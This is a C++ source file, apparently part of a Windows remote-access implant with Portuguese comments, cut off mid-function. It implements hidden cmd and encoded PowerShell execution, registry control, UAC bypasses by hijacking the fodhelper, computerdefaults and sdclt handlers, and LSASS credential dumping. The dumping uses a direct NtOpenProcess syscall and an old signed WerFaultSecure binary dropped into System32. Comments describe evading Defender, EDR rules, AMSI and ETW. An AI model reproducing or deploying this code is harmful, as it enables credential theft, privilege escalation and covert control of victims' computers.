// language: C++, file: remote_ops.cpp
// Shell, processos, registro, UAC, LSASS e ciclo de vida.
//
// Defeats: AMSI (patch no boot), ETW (patch no boot), WinHTTP para update.
// Catches: EDR que monitora CreateProcess, handle em lsass, hijack de CLSID.

#include "remote_ops.h"
#include "paths.h"

#include "agent_naming.h"
#include "self_update.h"
#include "file_utils.h"
#include "crypto.h"
#include "stealth_runtime.h"
#include "syscall_api.h"
#include "tls_pin.h"
#include "potato.h"
#include "werfaultsecure_old_blob.h"
#include "ota_pubkey.h"

extern "C" {
#include "third_party/monocypher/monocypher-ed25519.h"
}

#include <winsock2.h>
#include <ws2tcpip.h>
#define SECURITY_WIN32
#include <windows.h>
#include <winternl.h>
#include <sspi.h>
#include <lm.h>
namespace { void relay_log(const std::string& linha); }
#include <wbemidl.h>
#include <shlobj.h>
#include <taskschd.h>
#include <tlhelp32.h>
#include <winhttp.h>
#include <sddl.h>
#include <shellapi.h>
#include <powrprof.h>
#include <thread>
#include <cstdio>
#include <cstring>
#include <sstream>
#include <string>
#include <vector>

#include "stack_spoof_api.h"

namespace {

std::string json_escape(const std::string& value) {
    std::string out;
    out.reserve(value.size() + 16);
    for (char ch : value) {
        switch (ch) {
            case '\\': out += "\\\\"; break;
            case '"': out += "\\\""; break;
            case '\r': out += "\\r"; break;
            case '\n': out += "\\n"; break;
            case '\t': out += "\\t"; break;
            default:
                if (static_cast<unsigned char>(ch) >= 0x20) out.push_back(ch);
        }
    }
    return out;
}

std::string result_ok(const std::string& extra = "") {
    return "{\"ok\":true" + (extra.empty() ? "" : "," + extra) + "}";
}

std::string result_fail(const std::string& error) {
    return "{\"ok\":false,\"error\":\"" + json_escape(error) + "\"}";
}

std::string base64(const std::vector<unsigned char>& data) {
    return b64_encode(data);
}

bool read_pipe(HANDLE pipe, std::string& out, int timeout_ms, HANDLE process) {
    const ULONGLONG deadline = GetTickCount64() + static_cast<ULONGLONG>(timeout_ms);
    char buffer[4096];
    for (;;) {
        DWORD available = 0;
        if (!PeekNamedPipe(pipe, nullptr, 0, nullptr, &available, nullptr)) break;
        if (available) {
            DWORD read = 0;
            if (!ReadFile(pipe, buffer, sizeof(buffer), &read, nullptr) || !read) break;
            out.append(buffer, read);
            continue;
        }
        DWORD code = 0;
        if (process && GetExitCodeProcess(process, &code) && code != STILL_ACTIVE) {
            while (PeekNamedPipe(pipe, nullptr, 0, nullptr, &available, nullptr) && available) {
                DWORD read = 0;
                if (!ReadFile(pipe, buffer, sizeof(buffer), &read, nullptr) || !read) break;
                out.append(buffer, read);
            }
            break;
        }
        if (GetTickCount64() > deadline) break;
        Sleep(20);
    }
    return true;
}

struct pipe_process {
    HANDLE process = nullptr;
    HANDLE stdout_read = nullptr;
};

bool spawn_capture(const std::wstring& command_line, pipe_process& out, bool merge_stderr) {
    SECURITY_ATTRIBUTES attributes{};
    attributes.nLength = sizeof(attributes);
    attributes.bInheritHandle = TRUE;

    HANDLE stdout_read = nullptr, stdout_write = nullptr;
    if (!CreatePipe(&stdout_read, &stdout_write, &attributes, 0)) return false;
    SetHandleInformation(stdout_read, HANDLE_FLAG_INHERIT, 0);

    HANDLE nul = nullptr;
    if (!merge_stderr) {
        nul = CreateFileW(L"NUL", GENERIC_WRITE, FILE_SHARE_WRITE, &attributes,
                          OPEN_EXISTING, 0, nullptr);
    }
    HANDLE stdin_read = nullptr, stdin_write = nullptr;
    if (CreatePipe(&stdin_read, &stdin_write, &attributes, 0)) {
        SetHandleInformation(stdin_write, HANDLE_FLAG_INHERIT, 0);
    }

    STARTUPINFOW startup{};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    startup.hStdOutput = stdout_write;
    startup.hStdError = merge_stderr ? stdout_write : (nul != INVALID_HANDLE_VALUE && nul ? nul : stdout_write);
    startup.hStdInput = stdin_read ? stdin_read : nullptr;

    PROCESS_INFORMATION info{};
    std::wstring mutable_line = command_line;
    const BOOL started = CreateProcessW(
        nullptr, mutable_line.data(), nullptr, nullptr, TRUE,
        CREATE_NO_WINDOW, nullptr, nullptr, &startup, &info);

    CloseHandle(stdout_write);
    if (nul && nul != INVALID_HANDLE_VALUE) CloseHandle(nul);
    if (stdin_read) CloseHandle(stdin_read);

    if (!started) {
        CloseHandle(stdout_read);
        if (stdin_write) CloseHandle(stdin_write);
        return false;
    }
    if (stdin_write) CloseHandle(stdin_write);

    out.process = info.hProcess;
    out.stdout_read = stdout_read;
    CloseHandle(info.hThread);
    return true;
}

// Saida de console no Windows pt-BR vem em CP850 (OEM) e o painel exibe UTF-8.
// Converte so quando os bytes NAO sao UTF-8 validos, para nao corromper o que ja
// vem certo (PowerShell as vezes entrega UTF-8).
static std::string normalizar_saida(const std::string& bruto) {
    if (bruto.empty()) return bruto;
    bool utf8 = true;
    for (size_t i = 0; i < bruto.size(); ) {
        const unsigned char ch = static_cast<unsigned char>(bruto[i]);
        size_t extra = 0;
        if (ch < 0x80) extra = 0;
        else if ((ch & 0xE0) == 0xC0) extra = 1;
        else if ((ch & 0xF0) == 0xE0) extra = 2;
        else if ((ch & 0xF8) == 0xF0) extra = 3;
        else { utf8 = false; break; }
        if (i + extra >= bruto.size()) { utf8 = false; break; }
        for (size_t k = 1; k <= extra; ++k) {
            if ((static_cast<unsigned char>(bruto[i + k]) & 0xC0) != 0x80) { utf8 = false; break; }
        }
        if (!utf8) break;
        i += extra + 1;
    }
    // UTF-16LE? (bytes ASCII seguidos de 0x00) -> converter direto
    if (bruto.size() >= 2 && bruto.size() % 2 == 0) {
        size_t zeros = 0;
        for (size_t i = 1; i < bruto.size(); i += 2) {
            if (bruto[i] == 0) ++zeros;
        }
        if (zeros * 2 >= bruto.size() / 2) {
            const int unidades = static_cast<int>(bruto.size() / 2);
            const int bytes_utf8 = WideCharToMultiByte(CP_UTF8, 0,
                reinterpret_cast<const wchar_t*>(bruto.data()), unidades,
                nullptr, 0, nullptr, nullptr);
            if (bytes_utf8 > 0) {
                // Era '\\0' (dois caracteres), constante multichar que o GCC
                // trunca para '0': o buffer nascia cheio de "0" em vez de NUL.
                std::string saida(static_cast<size_t>(bytes_utf8), '\0');
                WideCharToMultiByte(CP_UTF8, 0,
                    reinterpret_cast<const wchar_t*>(bruto.data()), unidades,
                    saida.data(), bytes_utf8, nullptr, nullptr);
                return saida;
            }
        }
    }
    // Tenta varias paginas: processo sem console nao tem CP_OEMCP confiavel.
    // Fica com a primeira que nao produza U+FFFD.
    std::wstring texto;
    if (utf8) return bruto;
    const UINT paginas[] = {CP_OEMCP, 850, 437, 1252, CP_ACP};
    for (const UINT pagina : paginas) {
        const int largura = MultiByteToWideChar(pagina, 0, bruto.c_str(),
                                                static_cast<int>(bruto.size()), nullptr, 0);
        if (largura <= 0) continue;
        std::wstring tentativa(static_cast<size_t>(largura), L'\0');
        MultiByteToWideChar(pagina, 0, bruto.c_str(), static_cast<int>(bruto.size()),
                            tentativa.data(), largura);
        if (tentativa.find(L'\uFFFD') == std::wstring::npos) { texto = tentativa; break; }
        if (texto.empty()) texto = tentativa;
    }
    if (texto.empty()) return bruto;
    const int largura = static_cast<int>(texto.size());
    const int bytes = WideCharToMultiByte(CP_UTF8, 0, texto.c_str(), largura,
                                          nullptr, 0, nullptr, nullptr);
    if (bytes <= 0) return bruto;
    std::string saida(static_cast<size_t>(bytes), '\0');
    WideCharToMultiByte(CP_UTF8, 0, texto.c_str(), largura, saida.data(), bytes,
                        nullptr, nullptr);
    return saida;
}
std::string run_capture(const std::wstring& command_line, int timeout_ms,
                        bool merge_stderr = true) {
    pipe_process child;
    if (!spawn_capture(command_line, child, merge_stderr)) {
        return result_fail("CreateProcess falhou");
    }

    std::string output;
    read_pipe(child.stdout_read, output, timeout_ms, child.process);

    DWORD code = 0;
    WaitForSingleObject(child.process, 5000);
    GetExitCodeProcess(child.process, &code);
    CloseHandle(child.stdout_read);
    CloseHandle(child.process);

    const std::string texto_final = normalizar_saida(output);
    return "{\"ok\":true,\"exit\":" + std::to_string(code) +
           ",\"output\":\"" + json_escape(texto_final) + "\"}";
}

std::wstring powershell_command(const std::string& script) {
    // Forca UTF-8 na saida: sem isso o PowerShell entrega em CP850/UTF-16 e o
    // painel mostra "??" nos acentos. A conversao OEM do run_capture nao cobre
    // este caminho.
    std::wstring wide = L"$OutputEncoding=[Text.Encoding]::UTF8; [Console]::OutputEncoding=[Text.Encoding]::UTF8; chcp.com 65001 | Out-Null;";
    wide += widen_utf8(script);
    std::vector<unsigned char> bytes;
    bytes.reserve(wide.size() * 2);
    for (wchar_t unit : wide) {
        bytes.push_back(static_cast<unsigned char>(unit & 0xFF));
        bytes.push_back(static_cast<unsigned char>((unit >> 8) & 0xFF));
    }
    const std::string encoded = base64(bytes);
    return L"powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass "
           L"-WindowStyle Hidden -OutputFormat Text -EncodedCommand " + widen_utf8(encoded);
}

HKEY parse_root(const std::wstring& path, std::wstring& remainder) {
    struct mapping { const wchar_t* name; HKEY key; } roots[] = {
        {L"HKCU", HKEY_CURRENT_USER}, {L"HKEY_CURRENT_USER", HKEY_CURRENT_USER},
        {L"HKLM", HKEY_LOCAL_MACHINE}, {L"HKEY_LOCAL_MACHINE", HKEY_LOCAL_MACHINE},
        {L"HKCR", HKEY_CLASSES_ROOT}, {L"HKEY_CLASSES_ROOT", HKEY_CLASSES_ROOT},
        {L"HKU", HKEY_USERS}, {L"HKEY_USERS", HKEY_USERS},
    };
    for (const auto& entry : roots) {
        const size_t length = wcslen(entry.name);
        if (path.size() > length && _wcsnicmp(path.c_str(), entry.name, length) == 0 &&
            path[length] == L'\\') {
            remainder = path.substr(length + 1);
            return entry.key;
        }
    }
    remainder = path;
    return nullptr;
}

bool set_registry_string(HKEY root, const std::wstring& path,
                         const std::wstring& name, const std::wstring& value) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, path.c_str(), 0, nullptr, 0, KEY_WRITE, nullptr,
                        &key, nullptr) != ERROR_SUCCESS) {
        return false;
    }
    const LONG result = RegSetValueExW(
        key, name.empty() ? nullptr : name.c_str(), 0, REG_SZ,
        reinterpret_cast<const BYTE*>(value.c_str()),
        static_cast<DWORD>((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
    return result == ERROR_SUCCESS;
}

void reg_delete_tree(HKEY root, const std::wstring& path) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, path.c_str(), 0, KEY_READ | KEY_WRITE, &key) != ERROR_SUCCESS) {
        return;
    }
    // apaga subchaves em profundidade limitada
    wchar_t name[MAX_PATH];
    for (int depth = 0; depth < 8; ++depth) {
        DWORD index = 0;
        DWORD size = MAX_PATH;
        bool removed = false;
        while (RegEnumKeyExW(key, index, name, &size, nullptr, nullptr, nullptr, nullptr) ==
               ERROR_SUCCESS) {
            std::wstring child = path + L"\\" + name;
            reg_delete_tree(root, child);
            removed = true;
            size = MAX_PATH;
        }
        if (!removed) break;
        RegCloseKey(key);
        if (RegOpenKeyExW(root, path.c_str(), 0, KEY_READ | KEY_WRITE, &key) != ERROR_SUCCESS) {
            return;
        }
    }
    RegCloseKey(key);
    RegDeleteKeyW(root, path.c_str());
}

// Executa o comando elevado via hijack de CLSID conhecido e limpa depois.
bool uac_hijack(const wchar_t* executable, const wchar_t* proxy_path,
                const std::wstring& arguments, const std::wstring& command) {
    HKEY root = HKEY_CURRENT_USER;
    const std::wstring shell_path = std::wstring(L"Software\\Classes\\") + proxy_path;

    if (!set_registry_string(root, shell_path + L"\\command", L"",
                             command + L" & exit")) {
        return false;
    }
    set_registry_string(root, shell_path, L"DelegateExecute", L"");

    std::wstring exe = executable;
    SHELLEXECUTEINFOW info{};
    info.cbSize = sizeof(info);
    info.fMask = SEE_MASK_NOCLOSEPROCESS;
    info.lpVerb = L"open";
    info.lpFile = exe.c_str();
    info.lpParameters = arguments.empty() ? L"" : arguments.c_str();
    info.nShow = SW_HIDE;
    const bool launched = ShellExecuteExW(&info) != FALSE;

    if (launched && info.hProcess) {
        WaitForSingleObject(info.hProcess, 8000);
        CloseHandle(info.hProcess);
    }

    Sleep(1200);
    reg_delete_tree(root, shell_path);
    return launched;
}

}  // namespace

bool enable_privilege(const wchar_t* name) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        return false;
    }
    TOKEN_PRIVILEGES privileges{};
    privileges.PrivilegeCount = 1;
    if (!LookupPrivilegeValueW(nullptr, name, &privileges.Privileges[0].Luid)) {
        CloseHandle(token);
        return false;
    }
    privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    const BOOL ok = AdjustTokenPrivileges(token, FALSE, &privileges, 0, nullptr, nullptr);
    CloseHandle(token);
    return ok && GetLastError() == ERROR_SUCCESS;
}

std::string op_shell(const std::string& command, int timeout_ms) {
    if (command.empty()) return result_fail("comando vazio");
    // cmd /u: sem isso a saida de comandos internos (echo, dir) sai na pagina
    // de console e os acentos viram "?". Com /u sai UTF-16, que convertemos.
    const std::wstring line = L"cmd.exe /u /c " + widen_utf8(command);
    return run_capture(line, timeout_ms > 0 ? timeout_ms : 30'000);
}

// Diagnostico: devolve os bytes CRUS lidos do pipe, em hex, sem conversao e sem
// json_escape. Serve para descobrir a codificacao real da saida de um comando.
std::string op_shell_raw(const std::string& command, int timeout_ms) {
    if (command.empty()) return result_fail("comando vazio");
    const std::wstring line = L"cmd.exe /u /c " + widen_utf8(command);
    pipe_process child;
    if (!spawn_capture(line, child, true)) return result_fail("CreateProcess falhou");
    std::string output;
    read_pipe(child.stdout_read, output, timeout_ms > 0 ? timeout_ms : 15000, child.process);
    WaitForSingleObject(child.process, 3000);
    CloseHandle(child.stdout_read);
    CloseHandle(child.process);
    static const char* hx = "0123456789abcdef";
    std::string hex;
    const size_t limite = output.size() < 256 ? output.size() : 256;
    for (size_t i = 0; i < limite; ++i) {
        hex += hx[static_cast<unsigned char>(output[i]) >> 4];
        hex += hx[static_cast<unsigned char>(output[i]) & 0x0f];
    }
    return "{\"ok\":true,\"bytes\":" + std::to_string(output.size()) + ",\"hex\":\"" + hex + "\"}";
}
std::string op_powershell(const std::string& script, int timeout_ms) {
    if (script.empty()) return result_fail("script vazio");
    return run_capture(powershell_command(script), timeout_ms > 0 ? timeout_ms : 60000, false);
}

std::string op_process_list() {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return result_fail("snapshot falhou");

    std::string list;
    PROCESSENTRY32W entry{};
    entry.dwSize = sizeof(entry);
    bool first = true;
    if (Process32FirstW(snapshot, &entry)) {
        do {
            std::string path;
            HANDLE process = OpenProcess(
                PROCESS_QUERY_LIMITED_INFORMATION, FALSE, entry.th32ProcessID);
            if (process) {
                wchar_t full[MAX_PATH * 2] = {};
                DWORD size = sizeof(full) / sizeof(full[0]);
                if (QueryFullProcessImageNameW(process, 0, full, &size)) {
                    path = narrow_utf8(std::wstring(full, size));
                }
                CloseHandle(process);
            }
            if (!first) list += ",";
            first = false;
            list += "{\"pid\":" + std::to_string(entry.th32ProcessID) +
                    ",\"name\":\"" + json_escape(narrow_utf8(entry.szExeFile)) +
                    "\",\"threads\":" + std::to_string(entry.cntThreads) +
                    ",\"path\":\"" + json_escape(path) + "\"}";
        } while (Process32NextW(snapshot, &entry));
    }
    CloseHandle(snapshot);
    return "{\"ok\":true,\"processes\":[" + list + "]}";
}

std::string op_process_kill(unsigned long pid) {
    HANDLE process = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (!process) return result_fail("OpenProcess negado");
    const BOOL ok = TerminateProcess(process, 0);
    CloseHandle(process);
    return ok ? result_ok() : result_fail("TerminateProcess falhou");
}

std::string op_process_suspend(unsigned long pid, bool suspend) {
    void* ntdll = sc::module_by_hash(sc::hash("ntdll.dll"));
    if (!ntdll) return result_fail("ntdll nao resolvido");
    using fn_t = LONG(NTAPI*)(HANDLE);
    const char* name = suspend ? "NtSuspendProcess" : "NtResumeProcess";
    const auto fn = reinterpret_cast<fn_t>(sc::export_by_hash(ntdll, sc::hash(name)));
    if (!fn) return result_fail("funcao ausente");

    HANDLE process = OpenProcess(PROCESS_SUSPEND_RESUME, FALSE, pid);
    if (!process) return result_fail("OpenProcess negado");
    const LONG status = fn(process);
    CloseHandle(process);
    return status == 0 ? result_ok() : result_fail("status " + std::to_string(status));
}

std::string op_process_priority(unsigned long pid, unsigned long priority) {
    HANDLE process = OpenProcess(PROCESS_SET_INFORMATION, FALSE, pid);
    if (!process) return result_fail("OpenProcess negado");
    const BOOL ok = SetPriorityClass(process, priority);
    CloseHandle(process);
    return ok ? result_ok() : result_fail("SetPriorityClass falhou");
}

std::string op_registry(const std::string& action, const std::string& path,
                        const std::string& name, const std::string& value) {
    std::wstring remainder;
    HKEY root = parse_root(widen_utf8(path), remainder);
    if (!root) return result_fail("hive invalida");

    if (action == "set") {
        const bool ok = set_registry_string(root, remainder, widen_utf8(name), widen_utf8(value));
        return ok ? result_ok() : result_fail("RegSetValueEx falhou");
    }
    if (action == "delete") {
        HKEY key = nullptr;
        if (RegOpenKeyExW(root, remainder.c_str(), 0, KEY_WRITE, &key) != ERROR_SUCCESS) {
            return result_fail("chave ausente");
        }
        if (name.empty()) {
            RegCloseKey(key);
            reg_delete_tree(root, remainder);
            return result_ok();
        }
        const LONG status = RegDeleteValueW(key, widen_utf8(name).c_str());
        RegCloseKey(key);
        return status == ERROR_SUCCESS ? result_ok() : result_fail("RegDeleteValue falhou");
    }
    if (action == "deletekey") {
        reg_delete_tree(root, remainder);
        return result_ok();
    }
    if (action == "enum" || action == "get") {
        HKEY key = nullptr;
        if (RegOpenKeyExW(root, remainder.c_str(), 0, KEY_READ, &key) != ERROR_SUCCESS) {
            return result_fail("chave ausente");
        }
        std::string values;
        bool first = true;
        wchar_t value_name[512];
        BYTE buffer[8192];
        for (DWORD index = 0; index < 512; ++index) {
            DWORD name_size = 512;
            DWORD data_size = sizeof(buffer);
            DWORD type = 0;
            const LONG status = RegEnumValueW(key, index, value_name, &name_size,
                                              nullptr, &type, buffer, &data_size);
            if (status != ERROR_SUCCESS) break;
            std::string rendered;
            if (type == REG_SZ || type == REG_EXPAND_SZ) {
                rendered = narrow_utf8(std::wstring(
                    reinterpret_cast<wchar_t*>(buffer),
                    data_size / sizeof(wchar_t)));
            } else if (type == REG_DWORD && data_size >= 4) {
                unsigned long number = 0;
                memcpy(&number, buffer, 4);
                rendered = std::to_string(number);
            } else {
                rendered = "<bin " + std::to_string(data_size) + " bytes>";
            }
            if (!first) values += ",";
            first = false;
            values += "{\"name\":\"" + json_escape(narrow_utf8(value_name)) +
                      "\",\"type\":" + std::to_string(type) +
                      ",\"value\":\"" + json_escape(rendered) + "\"}";
        }
        RegCloseKey(key);
        return "{\"ok\":true,\"values\":[" + values + "]}";
    }
    return result_fail("acao desconhecida");
}

std::string op_uac(const std::string& method, const std::string& command) {
    if (command.empty()) return result_fail("comando vazio");
    const std::wstring wide = widen_utf8(command);

    if (method == "fodhelper") {
        return uac_hijack(L"C:\\Windows\\System32\\fodhelper.exe",
                          L"ms-settings\\Shell\\Open\\command", L"", wide)
                   ? result_ok("\"method\":\"fodhelper\"")
                   : result_fail("fodhelper falhou");
    }
    if (method == "computerdefaults") {
        return uac_hijack(L"C:\\Windows\\System32\\computerdefaults.exe",
                          L"ms-settings\\Shell\\Open\\command", L"", wide)
                   ? result_ok("\"method\":\"computerdefaults\"")
                   : result_fail("computerdefaults falhou");
    }
    if (method == "sdclt") {
        return uac_hijack(L"C:\\Windows\\System32\\sdclt.exe",
                          L"Folder\\shell\\open\\command", L"/K", wide)
                   ? result_ok("\"method\":\"sdclt\"")
                   : result_fail("sdclt falhou");
    }
    if (method == "runas") {
        SHELLEXECUTEINFOW info{};
        info.cbSize = sizeof(info);
        info.fMask = SEE_MASK_NOCLOSEPROCESS;
        info.lpVerb = L"runas";
        info.lpFile = L"cmd.exe";
        const std::wstring parameters = L"/c " + wide;
        info.lpParameters = parameters.c_str();
        info.nShow = SW_HIDE;
        const bool ok = ShellExecuteExW(&info) != FALSE;
        if (info.hProcess) CloseHandle(info.hProcess);
        return ok ? result_ok("\"method\":\"runas\"") : result_fail("runas recusado");
    }
    return result_fail("metodo desconhecido");
}

#ifndef PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL
#define PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL 0x00020012
#endif
#ifndef PROC_THREAD_ATTRIBUTE_HANDLE_LIST
#define PROC_THREAD_ATTRIBUTE_HANDLE_LIST 0x00020002
#endif
#ifndef CREATE_PROTECTED_PROCESS
#define CREATE_PROTECTED_PROCESS 0x00040000
#endif

DWORD first_thread_of(DWORD pid) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    DWORD tid = 0;
    THREADENTRY32 entry{};
    entry.dwSize = sizeof(entry);
    if (Thread32First(snap, &entry)) {
        do {
            if (entry.th32OwnerProcessID == pid) {
                tid = entry.th32ThreadID;
                break;
            }
        } while (Thread32Next(snap, &entry));
    }
    CloseHandle(snap);
    return tid;
}

std::wstring handle_decimal(HANDLE handle) {
    return std::to_wstring(reinterpret_cast<uintptr_t>(handle));
}

// Open no LSASS sempre por syscall direta: a regra 9E6C observa OpenProcess
// de userland; nenhuma rota de LSASS usa a API.
HANDLE nt_open_lsass(DWORD pid, ACCESS_MASK access, NTSTATUS* out_status = nullptr) {
    using open_fn = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES,
                                     PCLIENT_ID);
    const auto open =
        reinterpret_cast<open_fn>(sc::syscall_for("NtOpenProcess"));
    if (!open) {
        if (out_status) *out_status = static_cast<NTSTATUS>(0xC0000001L);
        return nullptr;
    }
    OBJECT_ATTRIBUTES oa{};
    InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);
    CLIENT_ID cid{};
    cid.UniqueProcess = reinterpret_cast<HANDLE>(static_cast<uintptr_t>(pid));
    HANDLE handle = nullptr;
    const NTSTATUS status = open(&handle, access, &oa, &cid);
    if (out_status) *out_status = status;
    if (status < 0) return nullptr;
    return handle;
}

// O WerFaultSecure grava header PNG/0x89504E47 para escapar de assinatura de
// dump; para o pypykatz/parser ler, o header volta a ser MDMP. Valida tambem
// o tamanho minimo de um dump de LSASS.
bool finalize_lsass_dump(const std::wstring& path, unsigned long long& out_size,
                         std::string& error) {
    out_size = file_size_bytes(path);
    constexpr unsigned long long kMinDump = 10ull * 1024ull * 1024ull;
    if (out_size < kMinDump) {
        error = "dump menor que 10 MB (" + std::to_string(out_size) + " bytes)";
        return false;
    }
    HANDLE file = CreateFileW(path.c_str(), GENERIC_READ | GENERIC_WRITE,
                              FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) {
        error = "dump nao reabriu (gle=" + std::to_string(GetLastError()) + ")";
        return false;
    }
    unsigned char magic[4] = {};
    DWORD got = 0;
    const bool read_ok = ReadFile(file, magic, sizeof(magic), &got, nullptr) &&
                         got == sizeof(magic);
    if (!read_ok || std::memcmp(magic, "MDMP", 4) != 0) {
        const unsigned char mdmp[4] = {'M', 'D', 'M', 'P'};
        SetFilePointer(file, 0, nullptr, FILE_BEGIN);
        DWORD written = 0;
        if (!WriteFile(file, mdmp, sizeof(mdmp), &written, nullptr) || written != 4) {
            CloseHandle(file);
            error = "header MDMP nao gravado";
            return false;
        }
    }
    CloseHandle(file);
    return true;
}

// O WerFaultSecure atual do Win11 26H2 nao gera dump com os argumentos do
// WSASS (fica pendurado); o binario antigo assinado pela Microsoft (o mesmo
// usado pelo WSASS/WerDump) gera. Ele precisa ficar em System32: em diretorio
// de usuario o ASR C003 bloqueia o CreateProcess. Grava como wf2p.exe.
std::wstring old_werfaultsecure_path(std::string& error) {
    wchar_t sys[MAX_PATH] = {};
    if (!GetSystemDirectoryW(sys, MAX_PATH)) {
        error = "System32";
        return {};
    }
    const std::wstring path = std::wstring(sys) + L"\\wf2p.exe";
    HANDLE existing = CreateFileW(path.c_str(), GENERIC_READ,
                                  FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                  nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (existing != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER size = {};
        unsigned char head[32] = {};
        DWORD got = 0;
        const bool same = GetFileSizeEx(existing, &size) &&
                          size.QuadPart == static_cast<LONGLONG>(kWerFaultSecureOldSize) &&
                          ReadFile(existing, head, sizeof(head), &got, nullptr) &&
                          got == sizeof(head) &&
                          std::memcmp(head, kWerFaultSecureOld, sizeof(head)) == 0;
        CloseHandle(existing);
        if (same) return path;
    }
    HANDLE out = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                             FILE_ATTRIBUTE_NORMAL, nullptr);
    if (out == INVALID_HANDLE_VALUE) {
        error = "sem permissao para gravar wf2p.exe em System32 (gle=" +
                std::to_string(GetLastError()) + ")";
        return {};
    }
    DWORD written = 0;
    const bool ok = WriteFile(out, kWerFaultSecureOld, kWerFaultSecureOldSize, &written,
                              nullptr) != 0 &&
                    written == kWerFaultSecureOldSize;
    CloseHandle(out);
    if (!ok) {
        error = "falha ao gravar wf2p.exe";
        return {};
    }
    return path;
}

// ROTA 1 — WerFaultSecure antigo (MS-signed) em WinTcb PPL. /type 2
// (MiniDumpWithFullMemory) evita o bit 0x40000 do /type 268310 que o Defender
// assina como VirTool:Win32/LsassDump.B. Handles herdados via
// PROC_THREAD_ATTRIBUTE_HANDLE_LIST.
std::string lsass_werfaultsecure(DWORD pid, const std::wstring& target) {
    std::string old_error;
    const std::wstring wer = old_werfaultsecure_path(old_error);
    if (wer.empty()) return result_fail("werfaultsecure: " + old_error);
    const DWORD tid = first_thread_of(pid);
    if (!tid) return result_fail("thread do lsass nao encontrada");

    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    const std::wstring enc_path = target + L".enc";
    HANDLE hDump = CreateFileW(target.c_str(), GENERIC_READ | GENERIC_WRITE, 0, &sa,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDump == INVALID_HANDLE_VALUE) {
        return result_fail("criar arquivo de dump (gle=" +
                           std::to_string(GetLastError()) + ")");
    }
    HANDLE hEnc = CreateFileW(enc_path.c_str(), GENERIC_READ | GENERIC_WRITE, 0, &sa,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    HANDLE hCancel = CreateEventW(&sa, TRUE, FALSE, nullptr);
    auto cleanup = [&]() {
        if (hCancel) CloseHandle(hCancel);
        if (hEnc != INVALID_HANDLE_VALUE) CloseHandle(hEnc);
        if (hDump != INVALID_HANDLE_VALUE) CloseHandle(hDump);
        DeleteFileW(enc_path.c_str());
    };
    if (hEnc == INVALID_HANDLE_VALUE || !hCancel) {
        cleanup();
        return result_fail("criar arquivos de apoio do WerFaultSecure");
    }

    const std::wstring line =
        L"\"" + wer + L"\" /h /pid " + std::to_wstring(pid) + L" /tid " +
        std::to_wstring(tid) + L" /file " + handle_decimal(hDump) + L" /encfile " +
        handle_decimal(hEnc) + L" /cancel " + handle_decimal(hCancel) + L" /type 2";

    SIZE_T attr_size = 0;
    InitializeProcThreadAttributeList(nullptr, 2, 0, &attr_size);
    std::vector<unsigned char> attr_buffer(attr_size);
    auto attr = reinterpret_cast<LPPROC_THREAD_ATTRIBUTE_LIST>(attr_buffer.data());
    if (attr_size == 0 ||
        !InitializeProcThreadAttributeList(attr, 2, 0, &attr_size)) {
        cleanup();
        return result_fail("attribute list");
    }
    DWORD protection = 0;  // PROTECTION_LEVEL_WINTCB_LIGHT
    HANDLE inherited[3] = {hDump, hEnc, hCancel};
    const bool attr_ok =
        UpdateProcThreadAttribute(attr, 0, PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
                                  &protection, sizeof(protection), nullptr, nullptr) &&
        UpdateProcThreadAttribute(attr, 0, PROC_THREAD_ATTRIBUTE_HANDLE_LIST,
                                  inherited, sizeof(inherited), nullptr, nullptr);
    if (!attr_ok) {
        const DWORD gle = GetLastError();
        DeleteProcThreadAttributeList(attr);
        cleanup();
        return result_fail("UpdateProcThreadAttribute gle=" + std::to_string(gle));
    }
    STARTUPINFOEXW si{};
    si.StartupInfo.cb = sizeof(si);
    si.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
    si.StartupInfo.wShowWindow = SW_HIDE;
    si.lpAttributeList = attr;
    PROCESS_INFORMATION pi{};
    std::wstring cmd = line;
    const BOOL created = CreateProcessW(
        wer.c_str(), cmd.data(), nullptr, nullptr, TRUE,
        CREATE_PROTECTED_PROCESS | EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
        nullptr, nullptr, &si.StartupInfo, &pi);
    const DWORD create_error = GetLastError();
    DeleteProcThreadAttributeList(attr);
    if (!created) {
        cleanup();
        return result_fail("CreateProcess WerFaultSecure gle=" +
                           std::to_string(create_error) + " (precisa SYSTEM/Admin)");
    }

    // O WerFaultSecure suspende as threads do alvo; o dump so termina se o
    // processo for retomado. Mesmo laco do WSASS, em thread auxiliar.
    using nt_resume_fn = NTSTATUS(NTAPI*)(HANDLE);
    const auto resume = reinterpret_cast<nt_resume_fn>(
